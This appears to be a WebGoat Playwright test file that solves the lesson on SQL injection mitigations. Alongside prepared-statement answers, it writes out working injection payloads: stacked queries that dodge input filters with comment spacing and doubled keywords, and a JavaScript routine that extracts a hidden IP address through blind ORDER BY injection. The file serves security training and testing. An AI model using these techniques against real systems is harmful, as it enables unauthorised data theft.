/*
 * SPDX-FileCopyrightText: Copyright © 2026 WebGoat authors
 * SPDX-License-Identifier: GPL-2.0-or-later
 */
package org.owasp.webgoat.playwright.webgoat.lessons;

import static com.microsoft.playwright.assertions.PlaywrightAssertions.assertThat;
import static org.assertj.core.api.Assertions.assertThat;

import com.microsoft.playwright.Browser;
import org.junit.jupiter.api.AfterEach;
import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.api.DisplayName;
import org.junit.jupiter.api.Test;
import org.owasp.webgoat.playwright.webgoat.PlaywrightTest;
import org.owasp.webgoat.playwright.webgoat.helpers.Authentication;
import org.owasp.webgoat.playwright.webgoat.pages.lessons.AssignmentPage;

class SqlInjectionMitigationsLessonUITest extends PlaywrightTest {

  private AssignmentPage lesson;

  @BeforeEach
  void openLesson(Browser browser) {
    lesson = new AssignmentPage(Authentication.sylvester(browser));
    lesson.openReset("SqlInjectionMitigations");
  }

  @AfterEach
  void noPageErrors() {
    lesson.assertNoPageErrors();
  }

  /** Whether the server sorts by hostname (true) or by id (false) shows the answer. */
  private static final String FIND_IP_PREFIX =
      """
      async () => {
        const order = async (condition) => {
          const column = `(case when (${condition}) then hostname else id end)`;
          const url = 'SqlInjectionMitigations/servers?column=' + encodeURIComponent(column);
          return (await (await fetch(url)).json()).map((server) => server.id).join();
        };
        const yes = await order('1=1');
        if (yes === (await order('1=2'))) throw new Error('both orders are the same');
        let prefix = '';
        for (let position = 1; position <= 3; position++) {
          for (let digit = 0; digit <= 9; digit++) {
            const value =
              `select substring(ip,${position},1) from servers where hostname='webgoat-prd'`;
            if ((await order(`(${value}) = '${digit}'`)) === yes) {
              prefix += digit;
              break;
            }
          }
        }
        return prefix;
      }
      """;

  @Test
  @DisplayName("the completed code uses a prepared statement")
  void completeCode() {
    lesson.goToPage(5);
    lesson.button("Submit").click();
    assertThat(lesson.feedback()).isVisible();
    lesson.assertNotSolved(5);

    var values =
        new String[] {
          "getConnection",
          "PreparedStatement prep",
          "prepareStatement",
          "?",
          "?",
          "prep.setString(1,\"\")",
          "prep.setString(2,\"\")"
        };
    for (int i = 0; i < values.length; i++) {
      lesson.field("field" + (i + 1)).fill(values[i]);
    }
    lesson.button("Submit").click();

    lesson.assertSolved(5);
  }

  @Test
  @DisplayName("the code from the editor is compiled and checked")
  void writeCode() {
    lesson.goToPage(6);
    lesson.typeCode("editor", "this does not compile");
    lesson.button("Submit").click();
    assertThat(lesson.feedback()).isVisible();
    lesson.assertNotSolved(6);

    lesson.typeCode(
        "editor",
        """
        try {
        Connection conn = DriverManager.getConnection(DBURL, DBUSER, DBPW);
        PreparedStatement prep = conn.prepareStatement("select id from users where name = ?");
        prep.setString(1, "me");
        prep.execute();
        } catch (Exception e) { System.out.println("Something went wrong"); }""");
    lesson.button("Submit").click();

    lesson.assertSolved(6);
  }

  @Test
  @DisplayName("input validation alone does not stop the injection")
  void bypassInputValidation() {
    lesson.goToPage(9);
    var name = lesson.field("userid_sql_only_input_validation");
    name.fill("Smith'; select * from user_system_data;--");
    lesson.button("Get Account Info").click();
    assertThat(lesson.feedback()).isVisible();
    lesson.assertNotSolved(9);
    name.fill("Smith';SELECT/**/*/**/from/**/user_system_data;--");
    lesson.button("Get Account Info").click();
    lesson.assertSolved(9);

    lesson.goToPage(10);
    name = lesson.field("userid_sql_only_input_validation_on_keywords");
    name.fill("Smith';SELECT/**/*/**/from/**/user_system_data;--");
    lesson.button("Get Account Info").click();
    assertThat(lesson.feedback()).isVisible();
    lesson.assertNotSolved(10);
    name.fill("Smith';SESELECTLECT/**/*/**/FRFROMOM/**/user_system_data;--");
    lesson.button("Get Account Info").click();
    lesson.assertSolved(10);
  }

  @Test
  @DisplayName("the order of the servers shows the hidden IP address")
  void findIpAddress() {
    lesson.goToPage(12);
    var servers = lesson.getVisibleLessonPage().locator("#servers tr");
    assertThat(servers).hasCount(4);
    assertThat(lesson.getVisibleLessonPage().locator("#servers"))
        .not()
        .containsText("webgoat-prd");
    var sorted =
        lesson
            .getPage()
            .waitForResponse(
                "**/servers?column=hostname",
                () ->
                    lesson
                        .getVisibleLessonPage()
                        .locator("[onclick=\"getServers('hostname')\"]")
                        .click());
    assertThat(sorted.ok()).isTrue();

    lesson.field("ip").fill("1.130.219.202");
    lesson.button("Submit").click();
    assertThat(lesson.feedback()).isVisible();
    lesson.assertNotSolved(12);

    lesson.field("ip").fill(lesson.getPage().evaluate(FIND_IP_PREFIX) + ".130.219.202");
    lesson.button("Submit").click();

    lesson.assertSolved(12);
  }
}
